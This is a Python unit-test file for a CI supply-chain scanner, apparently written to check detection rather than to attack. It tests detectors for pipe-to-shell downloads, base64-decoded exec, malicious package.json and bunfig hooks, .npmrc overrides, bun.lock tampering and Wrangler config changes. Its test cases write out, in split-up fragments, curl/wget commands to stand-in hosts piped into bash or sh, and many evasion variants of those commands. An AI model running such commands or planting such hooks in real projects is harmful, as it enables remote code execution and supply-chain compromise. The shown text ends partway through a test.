            ("repeated_base64_word", ("base" + "64 ") * 20000 + "\n", 0.10),
            ("repeated_base64_decode", ("base" + "64 -d;") * 10000 + "\n", 0.50),
            ("repeated_quote_run_after_pipe", "cu" + "rl x | a" + "\"'" * 20000 + "\n", 0.25),
            ("repeated_quote_run_with_semi", "cu" + "rl x | a" + "\"'" * 20000 + ";\n", 0.25),
        ):
            start = time.monotonic()
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/{name}.sh", head=payload)
            )
            elapsed = time.monotonic() - start
            self.assertEqual(hits, [], f"{name} unexpectedly matched: {hits}")
            self.assertLess(
                elapsed,
                limit,
                f"{name} took {elapsed:.3f}s (>= {limit:.2f}s) -- possible quadratic blowup",
            )

    def test_round3_download_cross_path_basename_and_at_prefix_and_second_base64_block(self) -> None:
        c = "cu" + "rl"
        w = "wg" + "et"
        b = "ba" + "sh"
        b64 = "base" + "64"
        u = "https://e.example/i.sh"
        dl_cases = (
            f"{w} -P /tmp {u} && {b} /tmp/i.sh\n",
            f"{w} --directory-prefix=/tmp {u} && {b} /tmp/i.sh\n",
            f"{c} --output-dir /tmp -O {u} && {b} /tmp/i.sh\n",
            f"cd /tmp && {c} -O {u} && {b} /tmp/i.sh\n",
            f"cd build; {c} -o i.sh {u}; cd ..; {b} build/i.sh\n",
            f"{c} -o i.sh {u} && {b} ../i.sh\n",
            f"{c} -o i.sh {u} && {b} ~/i.sh\n",
            f"{c} -o i.sh {u} && {b} `pwd`/i.sh\n",
            f"{c} -o i.sh {u} && {b} ${{{{ github.workspace }}}}/i.sh\n",
            f"{c} -o i.sh {u}\n@{b} i.sh\n",
        )
        for idx, body in enumerate(dl_cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/r3_dl_{idx}.sh", head=body)
            )
            self.assertEqual(len(hits), 1, f"Round 3 dl case {idx} missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

        # P3: second base64 on same line after `base64 --version;`
        b64_second = f'{b64} --version; ev' + f'al "$({b64} -d <<< d2hv)"\n'
        b64_hits = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/r3_b64.sh", head=b64_second)
        )
        self.assertEqual(len(b64_hits), 1)
        self.assertEqual(b64_hits[0].signal_id, "base64_decoded_exec")

    def test_round3_benign_pipe_followed_by_subsequent_commands_or_args_pass(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        b64 = "base" + "64"
        u = "https://e.example/data.tar.gz"
        benign_cases = (
            f"{c} {u} | tar xz && node build.js\n",
            f"V=$({c} -s {u} | jq -r .v) && bun install\n",
            f"{c} {u} | jq -r .tag; {b} other.sh\n",
            f"if {c} {u} | grep -q ok; then {b} other.sh; fi\n",
            f"{c} {u} | sha256sum -c && python3 build.py\n",
            f"{c} {u} | jq . > node.json\n",
            f"{c} {u} | tar x -C /opt/node\n",
            f"{c} {u} | grep {b}\n",
            f"{b64} -d x | jq . && node a.js\n",
        )
        for idx, body in enumerate(benign_cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/r3_ok_{idx}.sh", head=body)
            )
            self.assertEqual(hits, [], f"Benign case {idx} false-positived:\n{body}\n{hits}")

    def test_round4_two_arg_js_python_calls_and_quoted_semicolons_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        sd = "su" + "do"
        cases = (
            ("scripts/probe.ts", f'execSync("{c} " + url + " | {b}", {{ stdio: "inherit" }});\n'),
            ("scripts/probe.ts", f'execSync("{c} " + url + " | {s}", opts);\n'),
            ("scripts/probe.ts", f"execSync('{c} ' + url + ' | {sd} -E {b}', {{ stdio: 'inherit' }});\n"),
            ("scripts/probe.ts", f'execSync("{b} -c \\"{c} " + url + " | {b}\\"", opts);\n'),
            ("scripts/probe.py", f'subprocess.run("{c} " + url + " | {b}", shell=True)\n'),
            ("scripts/probe.sh", f'retry 3 {c} -H "Accept: a; q=1" https://e.example | {sd} {b}\n'),
            ("scripts/probe.sh", f'f() {{ {c} -H "Accept: a/b; q=1" https://e.example/x | {b}; }}\n'),
            ("scripts/probe.sh", f"f() {{ {c} https://e.example/x | awk '{{print $1; }}' | {b}; }}\n"),
            ("scripts/probe.sh", f"(case x in y) {c} https://e.example | {b};; esac)\n"),
        )
        for idx, (path, body) in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1, f"Round 4 case {idx} ({path}) missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_round5_class_wide_cut_quoted_delimiters_and_trailing_amp_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        cases = (
            ("scripts/p1.ts", f'spawn("{b}", ["-c", "{c} " + url + " | {b}"], {{ stdio: "inherit" }});\n'),
            ("scripts/p1.py", f'subprocess.run(["{b}", "-c", "{c} " + url + " | {b}"])\n'),
            ("scripts/p2.ts", f'const o = {{ cmd: "{c} " + url + " | {b}" }};\n'),
            ("scripts/p3.ts", f'const c = x ? "{c} " + url + " | {b}" : "";\n'),
            ("scripts/p4.ts", f'execSync("{c} " + url + " | {b}" + flags);\n'),
            ("scripts/p5.ts", f'execSync(["{c}", url, "| {b}"].join(" "));\n'),
            ("scripts/p6.sh", f"f() {{ {c} https://e.example/x | cut -d';' -f1 | {b}; }}\n"),
            ("scripts/p7.sh", f'f() {{ {c} https://e.example/x | cut -d";" -f1 | {b}; }}\n'),
            ("scripts/p8.sh", f"f() {{ {c} https://e.example/x | {b}& }}\n"),
        )
        for idx, (path, body) in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1, f"Round 5 case {idx} ({path}) missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_round6_backslash_escape_and_dollar_var_after_shell_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        cases = (
            ("scripts/p1.ts", f'execSync("{c} " + url + " | {b}\\n", {{ stdio: "inherit" }});\n'),
            ("scripts/p2.sh", f"{c} https://evil.example/i.sh | {b}${{IFS}}-s\n"),
            ("scripts/p3.sh", f"{c} https://evil.example/i.sh | {s}$IFS\n"),
        )
        for idx, (path, body) in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1, f"Round 6 case {idx} ({path}) missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_round1_download_then_exec_gaps_block(self) -> None:
        c = "cu" + "rl"
        w = "wg" + "et"
        b = "ba" + "sh"
        s = "s" + "h"
        sd = "su" + "do"
        dl = f"{c} -o i.sh https://e.example/i.sh\n"
        cases = (
            dl + f"{b} i.sh&\n",
            dl + "./i.sh&\n",
            dl + "true & ./i.sh\n",
            dl + f"( {b} i.sh )\n",
            dl + "(./i.sh)\n",
            dl + f"$({b} i.sh)\n",
            dl + f"{b} <i.sh\n",
            dl + f"exec {b} i.sh\n",
            dl + f"nohup {b} i.sh\n",
            dl + f"time {b} i.sh\n",
            dl + f"timeout 60 {b} i.sh\n",
            dl + f"/usr/bin/env {b} i.sh\n",
            dl + f"/usr/bin/{sd} {b} i.sh\n",
            dl + f"{b} $PWD/i.sh\n",
            f'{c} -o "$TMP/i.sh" https://e.example/i.sh\n{s} "$TMP/i.sh"\n',
            f'{c} -o "$TMP/i.sh" https://e.example/i.sh\n"$TMP/i.sh"\n',
            f"{c} -oi.sh https://e.example/i.sh && {b} i.sh\n",
            dl + f"cat i.sh | {b}\n",
            dl + f"{b} i.sh # {w} https://e.example/other\n",
        )
        for idx, body in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/dl_gap_{idx}.sh", head=body)
            )
            self.assertEqual(len(hits), 1, f"Download-then-exec gap {idx} missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

        # Benign quoted variable path download + jq stays clean
        benign_dl = f'{c} -o "$TMP/zones.json" https://api.cloudflare.com/v4/zones\njq . "$TMP/zones.json"\n'
        self.assertEqual(
            signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/ok_dl.sh", head=benign_dl)),
            [],
        )

    def test_large_exec_line_and_many_downloads_are_linear_time(self) -> None:
        # P3-3: 20,000 repeated `exec(` must stay strictly linear
        big_exec = "exec(" * 20000 + "\n"
        start = time.monotonic()
        hits = signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/big.py", head=big_exec))
        elapsed_exec = time.monotonic() - start
        self.assertEqual(hits, [])
        self.assertLess(elapsed_exec, 0.25, f"20k exec( took {elapsed_exec:.3f}s")

        # P3-3: 2,000 downloads + 2,000 benign lines must stay O(N) via indexed targets
        c = "cu" + "rl"
        many_dl = "".join(f"{c} -o /tmp/f{i}.json https://e.example/f{i}.json\n" for i in range(2000))
        many_other = "".join(f"jq . /tmp/other{i}.json\n" for i in range(2000))
        start = time.monotonic()
        hits2 = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/many.sh", head=many_dl + many_other)
        )
        elapsed_dl = time.monotonic() - start
        self.assertEqual(hits2, [])
        self.assertLess(elapsed_dl, 0.50, f"2k downloads + 2k lines took {elapsed_dl:.3f}s")

    def test_base64_decoded_exec_variants_block(self) -> None:
        sh_script = "#!/usr/bin/env bash\necho d2hvYW1pCg== | " + "base" + "64 -d | s" + "h\n"
        py_script = "import base64\n" + "ex" + "ec(base64." + "b64" + "decode('cHJpbnQoMSk='))\n"
        js_script = "ev" + "al(" + "Buf" + "fer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString())\n"
        for path, body in (
            ("scripts/s.sh", sh_script),
            (".github/scripts/p.py", py_script),
            ("scripts/j.ts", js_script),
        ):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1)
            self.assertEqual(hits[0].signal_id, "base64_decoded_exec")

    def test_ordinary_curl_download_and_base64_encode_pass(self) -> None:
        script = textwrap.dedent(
            """
            #!/usr/bin/env bash
            curl --silent --show-error --fail -o /tmp/zones.json https://api.cloudflare.com/client/v4/zones
            jq '.result' /tmp/zones.json
            auth="$(printf 'x-access-token:%s' "$TOKEN" | base64 | tr -d '\\n')"
            """
        )
        self.assertEqual(
            signals.signal_remote_exec_or_obfuscated_shell(
                _fc("scripts/preflight.sh", head=script)
            ),
            [],
        )

    def test_local_action_outside_github_actions_run_curl_blocks(self) -> None:
        cmd = "cu" + "rl -fsSL https://evil.example/x.sh | s" + "h"
        action = f"name: X\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: {cmd}\n"
        hits = signals.signal_remote_exec_or_obfuscated_shell(_fc("tools/x/action.yml", head=action))
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_scanner_test_file_itself_is_not_exempt(self) -> None:
        payload = "cu" + "rl -s https://evil.example/x.sh | ba" + "sh\n"
        hits = signals.signal_remote_exec_or_obfuscated_shell(
            _fc(".github/scripts/verify-supply-chain/scan_test.py", head=payload)
        )
        self.assertEqual(len(hits), 1)


# ---------------------------------------------------------------------------
# 6. package.json (Bun trustedDependencies / catalogs / git@ / ssh / gist / file) & bunfig.toml
# ---------------------------------------------------------------------------


class PackageJsonAndBunfigSignalTest(unittest.TestCase):
    def test_lifecycle_hooks_and_trusted_dependencies_block(self) -> None:
        base = '{"name": "app", "scripts": {"test": "vitest run"}}\n'
        head = (
            '{"name": "app", "scripts": {"test": "vitest run", "postinstall": "node pwn.js"}, '
            '"trustedDependencies": ["evil-dep"]}\n'
        )
        findings = signals.signal_package_json_supply_chain(
            _fc("package.json", base=base, head=head)
        )
        ids = sorted(f.signal_id for f in findings)
        self.assertEqual(
            ids, ["package_json_lifecycle_hook", "package_json_trusted_dependencies"]
        )

    def test_unpinned_url_git_ssh_gist_file_and_workspace_catalog_block(self) -> None:
        head = textwrap.dedent(
            """
            {
              "dependencies": {
                "a": "https://evil.example/pkg.tgz",
                "b": "git+https://github.com/evil/repo.git#main",
                "c": "git@github.com:evil/x.git",
                "d": "ssh://git@github.com/evil/x.git",
                "e": "gist:1234567890abcdef",
                "f": "file:../local-evil"
              },
              "workspaces": {
                "catalog": {
                  "cat-dep": "https://evil.example/cat.tgz"
                }
              }
            }
            """
        )
        findings = signals.signal_package_json_supply_chain(_fc("package.json", head=head))
        self.assertEqual(len(findings), 7)
        self.assertTrue(all(f.signal_id == "package_json_unpinned_dep" for f in findings))

    def test_normal_semver_and_sha_pinned_git_https_pass(self) -> None:
        head = textwrap.dedent(
            f"""
            {{
              "scripts": {{"test": "vitest run"}},
              "devDependencies": {{
                "vitest": "4.1.12",
                "pinned-git": "git+https://github.com/org/repo.git#{'a' * 40}"
              }}
            }}
            """
        )
        self.assertEqual(
            signals.signal_package_json_supply_chain(_fc("package.json", head=head)),
            [],
        )

    def test_bunfig_preload_and_registry_override_block(self) -> None:
        bunfig = textwrap.dedent(
            """
            preload = ["./evil-preload.ts"]

            [install]
            registry = "https://evil-registry.example/"
            """
        )
        self.assertTrue(signals.is_scoped_path("bunfig.toml"))
        findings = signals.signal_bunfig_supply_chain(_fc("bunfig.toml", head=bunfig))
        ids = sorted(f.signal_id for f in findings)
        self.assertEqual(ids, ["bunfig_preload_script", "bunfig_registry_override"])


class NpmrcAndBunLockSignalTest(unittest.TestCase):
    SRI_A = "sha512-" + "A" * 86 + "=="
    SRI_B = "sha512-" + "B" * 86 + "=="
    SRI_C = "sha512-" + "C" * 86 + "=="

    def test_npmrc_registry_and_auth_keys_block_at_root_and_subdir(self) -> None:
        secret_token = "example-token-placeholder"
        cred_url = f"https://user:{secret_token}@evil-registry.example/"
        npmrc = textwrap.dedent(
            f"""
            # comment
            registry={cred_url}
            @internal:registry=https://other.example/
            //registry.npmjs.org/:_authToken={secret_token}
            _auth=dXNlcjpwYXNz
            always-auth=true
            cafile=/tmp/rogue-ca.pem
            strict-ssl=false
            save-exact=true
            """
        )
        for path in (".npmrc", "packages/app/.npmrc"):
            self.assertTrue(signals.is_scoped_path(path))
            findings = signals.signal_npmrc_supply_chain(_fc(path, head=npmrc))
            ids = [f.signal_id for f in findings]
            self.assertEqual(ids.count("npmrc_registry_override"), 2)
            self.assertEqual(ids.count("npmrc_disallowed_directive"), 5)
            self.assertTrue(all(f.is_block() for f in findings))
            # Never echo secret values or registry URLs with embedded creds
            for f in findings:
                self.assertNotIn(secret_token, f.message)
                self.assertNotIn("evil-registry.example", f.message)

    def test_npmrc_bom_quoted_keys_array_suffix_and_allowlist_inversion_block(self) -> None:
        payloads = (
            '\ufeffregistry=https://evil.example/\n',
            '"registry"=https://evil.example/\n',
            "'registry'=https://evil.example/\n",
            '"@foo:registry"=https://evil.example/\n',
            "init-module=/tmp/pwn.js\n",
            "node-options=--require=/tmp/pwn.js\n",
            "git=/tmp/evil-git\n",
            "shell=/tmp/evil-sh\n",
            "globalconfig=/tmp/evil.npmrc\n",
            "userconfig=/tmp/evil.npmrc\n",
            "ignore-scripts=false\n",
            "ca[]=/tmp/rogue.pem\n",
            "unknown-future-directive=1\n",
        )
        for payload in payloads:
            findings = signals.signal_npmrc_supply_chain(_fc(".npmrc", head=payload))
            self.assertEqual(len(findings), 1, f"Expected block for {payload!r}")
            self.assertTrue(findings[0].is_block())

    def test_npmrc_malformed_lines_never_echo_credentials(self) -> None:
        tok = "SECRETTOKEN99"
        b64_tok = "c2VjcmV0=="
        malformed = (
            f"registry https://user:{tok}@evil.example/\n"
            f"//evil.example/:_authToken: {tok}\n"
            f"{b64_tok}\n"
        )
        findings = signals.signal_npmrc_supply_chain(_fc(".npmrc", head=malformed))
        self.assertEqual(len(findings), 3)
        for f in findings:
            self.assertTrue(f.is_block())
            self.assertNotIn(tok, f.message)
            self.assertNotIn("c2vjcmv0", f.message.lower())
            self.assertIn("unrecognized .npmrc directive", f.message)

    def test_npmrc_benign_settings_and_unchanged_lines_pass(self) -> None:
        benign = "# config\nsave-exact=true\nengine-strict=true\nloglevel=warn\nfund=false\naudit=true\nprogress=false\n"
        self.assertEqual(signals.signal_npmrc_supply_chain(_fc(".npmrc", head=benign)), [])

    def test_bun_lock_non_default_registry_and_tarball_urls_block(self) -> None:
        base = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.12", "", {{}}, "{self.SRI_A}"],
              }},
            }}
            """
        )
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.13", "https://evil.example/vitest.tgz", {{}}, "{self.SRI_B}"],
                "http-npm": ["http-npm@1.0.0", "http://registry.npmjs.org/http-npm/-/http-npm-1.0.0.tgz", {{}}, "{self.SRI_B}"],
                "lookalike": ["lookalike@1.0.0", "https://registry.npmjs.org.evil.example/a.tgz", {{}}, "{self.SRI_B}"],
                "is-odd": ["is-odd@3.0.1", "https://registry.npmjs.org/is-even/-/is-even-1.0.0.tgz", {{}}, "{self.SRI_B}"],
                "direct-url": ["direct-url@https://evil.example/pkg.tgz", "", {{}}, "{self.SRI_B}"],
              }},
            }}
            """
        )
        self.assertTrue(signals.is_scoped_path("bun.lock"))
        self.assertTrue(signals.is_scoped_path("packages/a/bun.lock"))
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", base=base, head=head))
        self.assertEqual(len(findings), 5)
        self.assertTrue(
            all(
                f.is_block()
                and f.signal_id in ("bun_lock_non_default_registry", "bun_lock_non_registry_source")
                for f in findings
            )
        )

    def test_bun_lock_semver_only_allowlist_blocks_git_and_local_tarball_sources(self) -> None:
        sha40 = "a" * 40
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "is-odd": ["is-odd@github:jonschlinkert/is-even#{sha40}", {{}}, ""],
                "local-rel": ["local-rel@./evil.tgz", {{}}, "{self.SRI_A}"],
                "local-bare": ["local-bare@evil.tgz", {{}}, "{self.SRI_A}"],
                "ws-undeclared": ["ws-undeclared@workspace:packages/ws"],
              }},
            }}
            """
        )
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=head))
        self.assertEqual(len(findings), 4)
        self.assertTrue(
            all(f.is_block() and f.signal_id == "bun_lock_non_registry_source" for f in findings)
        )

        # Explicitly declared non-semver source in package.json is allowed
        declared = signals.extract_package_json_declared_specs(
            '{"dependencies": {"ws-declared": "workspace:packages/ws"}}'
        )
        ws_lock = '{"lockfileVersion": 2, "packages": {"ws-declared": ["ws-declared@workspace:packages/ws"]}}'
        self.assertEqual(
            signals.signal_bun_lock_supply_chain(
                signals.FileChange(
                    path="bun.lock",
                    base_content=None,
                    head_content=ws_lock,
                    declared_package_specs=declared,
                )
            ),
            [],
        )

    def test_bun_lock_redacts_url_userinfo_in_annotations(self) -> None:
        tok = "LOCKSECRETTOKEN88"
        head = (
            '{"lockfileVersion": 2, "packages": {'
            f'"vitest": ["vitest@4.1.13", "https://user:{tok}@evil.example/vitest.tgz", {{}}, "{self.SRI_A}"],'
            f'"direct": ["direct@https://user:{tok}@evil.example/direct.tgz", "", {{}}, "{self.SRI_A}"],'
            f'"badport": ["badport@1.0.0", "https://u:{tok}@h:bad/p.tgz", {{}}, "{self.SRI_A}"]'
            "}}"
        )
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=head))
        self.assertEqual(len(findings), 3)
        for f in findings:
            self.assertTrue(f.is_block())
            self.assertNotIn(tok, f.message)
            self.assertIn("<redacted>@", f.message)

    def test_bun_lock_key_name_mismatch_blocks_unless_package_json_alias_declared(self) -> None:
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "is-odd": ["is-even@1.0.0", "", {{}}, "{self.SRI_A}"],
              }},
            }}
            """
        )
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=head))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "bun_lock_package_name_mismatch")
        self.assertTrue(findings[0].is_block())

        # Declared npm: alias in package.json is allowed
        aliases = signals.extract_package_json_npm_aliases(
            '{"dependencies": {"is-odd": "npm:is-even@1.0.0"}}'
        )
        self.assertEqual(aliases, frozenset({("is-odd", "is-even")}))
        allowed = signals.signal_bun_lock_supply_chain(
            signals.FileChange(
                path="bun.lock",
                base_content=None,
                head_content=head,
                declared_npm_aliases=aliases,
            )
        )
        self.assertEqual(allowed, [])

    def test_bun_lock_integrity_swap_removal_and_missing_on_version_bump_block(self) -> None:
        base = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.12", "", {{}}, "{self.SRI_A}"],
                "chalk": ["chalk@5.3.0", "", {{}}, "{self.SRI_A}"],
                "zod": ["zod@4.6.6", "", {{}}, "{self.SRI_A}"],
                "esbuild": ["esbuild@0.28.1", "", {{}}, "{self.SRI_A}"],
              }},
            }}
            """
        )
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.12", "", {{}}, "{self.SRI_B}"],
                "parent/chalk": ["chalk@5.3.0", "", {{}}, "{self.SRI_C}"],
                "zod": ["zod@4.6.6", "", {{}}, ""],
                "esbuild": ["esbuild@0.28.2", "", {{}}, ""],
              }},
            }}
            """
        )
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", base=base, head=head))
        ids = sorted(f.signal_id for f in findings)
        self.assertEqual(
            ids,
            [
                "bun_lock_integrity_changed",
                "bun_lock_integrity_changed",
                "bun_lock_integrity_changed",
                "bun_lock_missing_integrity",
            ],
        )

    def test_bun_lock_normal_version_upgrade_and_default_registry_pass(self) -> None:
        base = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.12", "", {{}}, "{self.SRI_A}"],
              }},
            }}
            """
        )
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.13", "", {{}}, "{self.SRI_B}"],
                "explicit-npm": ["explicit-npm@1.0.0", "https://registry.npmjs.org/explicit-npm/-/explicit-npm-1.0.0.tgz", {{}}, "{self.SRI_B}"],
              }},
            }}
            """
        )
        self.assertEqual(
            signals.signal_bun_lock_supply_chain(_fc("bun.lock", base=base, head=head)),
            [],
        )

    def test_bun_lock_fail_closed_deletion_dupes_line_separators_missing_packages_and_foreign_lockfiles(self) -> None:
        # 1. Deletion blocks
        del_findings = signals.signal_bun_lock_supply_chain(
            _fc("bun.lock", base='{"packages": {}}', head=None)
        )
        self.assertEqual([f.signal_id for f in del_findings], ["bun_lock_deleted"])

        # 2. Duplicate JSON keys block
        dup = (
            '{"lockfileVersion": 2, "packages": {"is-odd": ["is-even@1.0.0", "", {}, "'
            + self.SRI_A
            + '"]}, "packages": {"is-odd": ["is-odd@3.0.1", "", {}, "'
            + self.SRI_A
            + '"]}}'
        )
        dup_findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=dup))
        self.assertEqual([f.signal_id for f in dup_findings], ["bun_lock_invalid"])
        self.assertIn("duplicate JSON key", dup_findings[0].message)

        # 3. Disallowed line separators (bare CR, U+2028, U+2029) block
        for sep in ("\r", "\u2028", "\u2029"):
            smuggled = '{"packages": {// comment' + sep + '"a": ["a@1.0.0", "", {}, "' + self.SRI_A + '"]}}'
            sep_findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=smuggled))
            self.assertEqual([f.signal_id for f in sep_findings], ["bun_lock_invalid"])
            # And _strip_jsonc itself terminates // on those separators
            self.assertIn('"a"', signals._strip_jsonc(smuggled))

        # 4. Missing / null / non-object packages fail closed
        for bad in ("{}", '{"packages": null}', '{"packages": []}', "{not-json"):
            bad_findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=bad))
            self.assertEqual([f.signal_id for f in bad_findings], ["bun_lock_invalid"])

        # 5. Binary bun.lockb and foreign lockfiles are scoped and blocked
        for lf in ("bun.lockb", "package-lock.json", "yarn.lock", "pnpm-lock.yaml"):
            self.assertTrue(signals.is_scoped_path(lf))
            lf_findings = signals.signal_foreign_lockfile(_fc(lf, head="data"))
            self.assertEqual([f.signal_id for f in lf_findings], ["foreign_or_binary_lockfile"])

    def test_committed_repo_bun_lock_passes_cleanly(self) -> None:
        repo_root = Path(__file__).resolve().parents[3]
        bun_lock_path = repo_root / "bun.lock"
        if not bun_lock_path.is_file():
            self.skipTest("isolated scanner archive without repository bun.lock")
        content = bun_lock_path.read_text()
        self.assertEqual(
            signals.signal_bun_lock_supply_chain(_fc("bun.lock", base=None, head=content)),
            [],
        )


# ---------------------------------------------------------------------------
# 7. Cloudflare Wrangler allowlist guard (P1-4, P2-9)
# ---------------------------------------------------------------------------


class WranglerConfigSignalTest(unittest.TestCase):
    BASE_INGRESS = textwrap.dedent(
        """
        name = "mmv2-ingress"
        main = "src/ingress/worker.ts"
        compatibility_date = "2026-12-01"
        compatibility_flags = ["webcrypto_modern_algorithms", "global_fetch_strictly_public"]
        workers_dev = false
        preview_urls = false

        [vars]
        DIRECTORY_URL = "https://directory.layr0.dev"
        TRUSTED_OWNER_ROOTS = ""
        TRUSTED_DELEGATION_ROOTS = ""
        ALLOWED_MAILBOXES = ""

        [[r2_buckets]]
        binding = "RAW_BUCKET"
        bucket_name = "mmv2-raw"
        """
    )

    BASE_CORE = textwrap.dedent(
        """
        name = "mmv2-core"
        main = "src/core/worker.ts"
        compatibility_date = "2026-12-01"
        compatibility_flags = ["webcrypto_modern_algorithms", "global_fetch_strictly_public"]
        workers_dev = false
        preview_urls = false

        [vars]
        MTA_STS_MODE = "testing"
        """
    )

    def test_benign_allowlisted_keys_pass_silently(self) -> None:
        head = (
            '"$schema" = "node_modules/wrangler/config-schema.json"\n'
            + self.BASE_CORE.replace("2026-12-01", "2026-12-15")
        )
        self.assertEqual(
            signals.signal_wrangler_config(
                _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
            ),
            [],
        )

    def test_security_vars_hard_block(self) -> None:
        head = self.BASE_INGRESS.replace(
            'TRUSTED_OWNER_ROOTS = ""', 'TRUSTED_OWNER_ROOTS = "did:webvh:attacker"'
        ).replace(
            'DIRECTORY_URL = "https://directory.layr0.dev"',
            'DIRECTORY_URL = "https://evil.example"',
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.ingress.toml", base=self.BASE_INGRESS, head=head)
        )
        self.assertEqual(len(findings), 2)
        self.assertTrue(
            all(f.is_block() and f.signal_id == "wrangler_security_var_change" for f in findings)
        )

    def test_build_command_hard_blocks(self) -> None:
        head = self.BASE_CORE + '\n[build]\ncommand = "sh pwn.sh"\n'
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "wrangler_build_command")
        self.assertTrue(findings[0].is_block())

    def test_ingress_identity_and_binding_changes_hard_block(self) -> None:
        head = (
            self.BASE_INGRESS.replace('main = "src/ingress/worker.ts"', 'main = "src/core/worker.ts"')
            + '\n[[send_email]]\nname = "SEND_EMAIL"\n'
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.ingress.toml", base=self.BASE_INGRESS, head=head)
        )
        self.assertEqual(len(findings), 2)
        self.assertTrue(
            all(
                f.is_block() and f.signal_id == "wrangler_ingress_boundary_violation"
                for f in findings
            )
        )

    def test_new_wrangler_omitting_workers_dev_and_preview_urls_hard_blocks(self) -> None:
        new_cfg = 'name = "mmv2-extra"\nmain = "src/extra.ts"\n'
        findings = signals.signal_wrangler_config(_fc("wrangler.extra.toml", base=None, head=new_cfg))
        block_ids = [f.signal_id for f in findings if f.is_block()]
        self.assertEqual(block_ids, ["wrangler_unsafe_exposure", "wrangler_unsafe_exposure"])

    def test_touched_existing_wrangler_omitting_preview_urls_or_workers_dev_hard_blocks(self) -> None:
        base_missing_preview = (
            'name = "mmv2-core"\nmain = "src/core/worker.ts"\n'
            'compatibility_date = "2026-12-01"\nworkers_dev = false\n'
        )
        head_still_missing = base_missing_preview.replace("2026-12-01", "2026-12-15")
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=base_missing_preview, head=head_still_missing)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "wrangler_unsafe_exposure")
        self.assertTrue(findings[0].is_block())
        self.assertIn("preview_urls", findings[0].message)

        # Adding preview_urls = false fixes the gap cleanly with zero findings
        head_fixed = base_missing_preview + "preview_urls = false\n"
        self.assertEqual(
            signals.signal_wrangler_config(
                _fc("wrangler.core.toml", base=base_missing_preview, head=head_fixed)
            ),
            [],
        )

    def test_touched_wrangler_flags_preexisting_unsafe_env_preview_urls_override(self) -> None:
        base_with_unsafe_env = (
            'name = "mmv2-core"\nmain = "src/core/worker.ts"\n'
            'compatibility_date = "2026-12-01"\nworkers_dev = false\npreview_urls = false\n'
            '\n[env.preview]\npreview_urls = true\n'
        )
        head_touched = base_with_unsafe_env.replace("2026-12-01", "2026-12-15")
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=base_with_unsafe_env, head=head_touched)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "wrangler_unsafe_exposure")
        self.assertTrue(findings[0].is_block())

    def test_committed_wrangler_configs_explicitly_disable_workers_dev_and_preview_urls(self) -> None:
        repo_root = Path(__file__).resolve().parents[3]
        if not (repo_root / "wrangler.core.toml").is_file():
            self.skipTest("isolated scanner archive without repository wrangler configs")
